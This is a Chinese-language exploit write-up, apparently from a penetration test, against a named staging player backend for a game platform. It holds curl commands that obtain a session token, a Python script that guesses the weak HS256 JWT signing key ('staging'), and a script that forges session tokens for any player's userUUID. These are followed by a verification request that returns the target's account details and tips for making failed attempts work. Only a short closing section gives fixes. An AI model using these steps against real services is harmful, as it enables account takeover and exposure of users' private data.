# Rubyscion / Scion staging 玩家会话 JWT HS256 弱密钥 → 任意 userUUID 会话伪造

## 0. 适用范围与前置
- 目标形态：Scion/PeakPlay 系玩家后端（Fastify），会话由 `POST /player/session/open` 签发 `sessionToken`。
- 实测环境：`https://api.staging.rubyscion.tech`（build 1.0.0-15608）。
- 必需请求头（staging 白名单，其它值 403/404，务必先做基线对照）：
  `Site-Domain: player-portal.staging.rubyscion.tech`
- 拿 userUUID 的来源（任选）：自建测试玩家、工单/邮件链接归档（`verify-email?token=`）、前端接口返回、排行榜/资料接口。
- 本地只需 Python3 + 标准库（hmac/hashlib/base64/json），不需要登录目标也能伪造。

## 1. 取一个真实 sessionToken（仅作离线比对样本）
```bash
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
BASE='https://api.staging.rubyscion.tech'
SD='player-portal.staging.rubyscion.tech'

# ① 取 Firebase web apiKey（零鉴权）
curl -s --noproxy '*' -A "$UA" -H "Site-Domain: $SD" \
  "$BASE/player/session/authconfig?userType=player"

# ② 用 apiKey 自助建号拿 idToken（前提 enabledProviders 含 email/password）
curl -s -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=<FIREBASE_WEB_API_KEY>" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<self>@example.com","password":"<StrongPass123!>","returnSecureToken":true}'

# ③ 换玩家会话
curl -s -X POST "$BASE/player/session/open" \
  -H "Site-Domain: $SD" -A "$UA" -H 'Content-Type: application/json' \
  -d '{"authenticationMethod":"firebase","firebaseToken":"<idToken>","userType":"player"}'
# → 200 {"sessionToken":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...."}
```
token claims（本实测）：`userUUID / sessionId / siteId / iat / exp`，header `{"alg":"HS256","typ":"JWT"}`。

## 2. 离线猜解签名密钥（核心判据：签名逐字节一致）
```python
#!/usr/bin/env python3
# crack: 对 header.payload 做 HMAC-SHA256，与 token 第三段比对
import base64, hmac, hashlib, sys

tok = open(sys.argv[1]).read().strip()
h, p, s = tok.split('.')
sig = base64.urlsafe_b64decode(s + '=' * (-len(s) % 4))
msg = f"{h}.{p}".encode()

cands = [
    'staging', 'secret', 'supersecret', 'changeme', 'jwt', 'jwtsecret',
    'session', 'player', 'rubyscion', 'scion', 'peakplay', 'dev', 'test',
    'password', '123456', 'admin', 'key', 'private',
]
for k in cands:
    if hmac.new(k.encode(), msg, hashlib.sha256).digest() == sig:
        print('HIT:', k)
        break
else:
    print('no hit — 扩字典：产品名/环境名/brand 变体 + 0-99999 数字后缀')
```
本目标命中：`secret = "staging"`（106 个候选内命中；先试产品/环境名，比字典爆破快得多）。

## 3. 伪造任意玩家会话
```python
#!/usr/bin/env python3
import base64, json, hmac, hashlib, time, uuid, sys

SECRET = b'staging'                 # 步骤 2 恢复出的密钥
TARGET = sys.argv[1]                # 目标玩家 userUUID
SITE   = sys.argv[2]                # 从任一合法 token 抄 siteId（本环境示例 1f21998c-6dbb-44c9-818a-1fd28ecc0125）

b64 = lambda x: base64.urlsafe_b64encode(x).rstrip(b'=')

hdr = b64(json.dumps({"alg": "HS256", "typ": "JWT"}, separators=(',', ':')).encode())
now = int(time.time())
payload = {
    "userUUID": TARGET,
    "sessionId": str(uuid.uuid4()),   # 随机即可：服务端不校验会话记录
    "siteId": SITE,
    "iat": now,
    "exp": now + 86400,
}
pl = b64(json.dumps(payload, separators=(',', ':')).encode())
sign = b64(hmac.new(SECRET, hdr + b'.' + pl, hashlib.sha256).digest())
print((hdr + b'.' + pl + b'.' + sign).decode())
```

## 4. 验证（有回显才算）
```bash
TOKEN=$(python3 forge.py '<TARGET_USER_UUID>' '<SITE_ID>')
curl -s --noproxy '*' -A "$UA" \
  -H "Site-Domain: $SD" -H "Authorization: Bearer $TOKEN" \
  "$BASE/player/account"
# 200 {"id":"<TARGET_USER_UUID>","name":"...","nickname":"...","email":"...","isBanned":false}
```
判据：HTTP 200 且响应 `id` 等于目标 UUID，即为该玩家的会话（无需其口令/其真实会话）。

## 5. 判据与边界（避免误报/误判）
- **sessionId 不校验**：改 sessionId/iat 保留原 userUUID → 仍 200。
- **签名确实通过的证据**：用随机不存在 userUUID → 500 `Cannot read properties of null (reading 'tags')`，说明已进入业务层（若验签失败会是 401/403）。
- **operator 面不由此打通**：token 注 `permissions/roles/userType=operator/isAdmin` 后请求 `/iam-ops/features` 仍 `403 Invalid permissions` —— 权限取自数据库记录，不是 claim。
- **跨环境不可想当然**：生产 `api.production.rubyscion.tech` / `api.peakplay.com` 本时段从本机、外部代理、平台代理池均 403，**生产密钥是否同为 "staging" 未验证**（证伪条件：生产 token 用 "staging" 重算签名不匹配）。

## 6. 失败时的常见原因
1. `Site-Domain` 缺失/值错 → 403/404，与签名无关，先做基线（换任意路径看 Fastify 404 信封）。
2. `exp` 过期或 `iat` 设成未来过大 → 401。
3. 404/403 且 token 明显合法 → 该环境可能校验 siteId↔Site-Domain 绑定，换回该 site 对应的 Site-Domain。
4. 500 只出现在 userUUID 不存在时，说明签名/格式正确，此时应去找真实 UUID，而不是怀疑密钥。
5. 密钥不命中：扩候选（brand 名、环境名、`<brand>2024!`、base36 ≤6 位），别急着判定“无弱密钥”。

## 7. 修复建议（供报告）
- 用高熵随机密钥（≥32 字节），按环境隔离，禁止 `staging`/产品名等可猜值。
- 服务端校验 sessionId 存在于会话表并绑定 userUUID + 吊销状态，而不仅验签。
- token 增加 `aud/iss` 与短 exp，并对会话接口做重放检测。
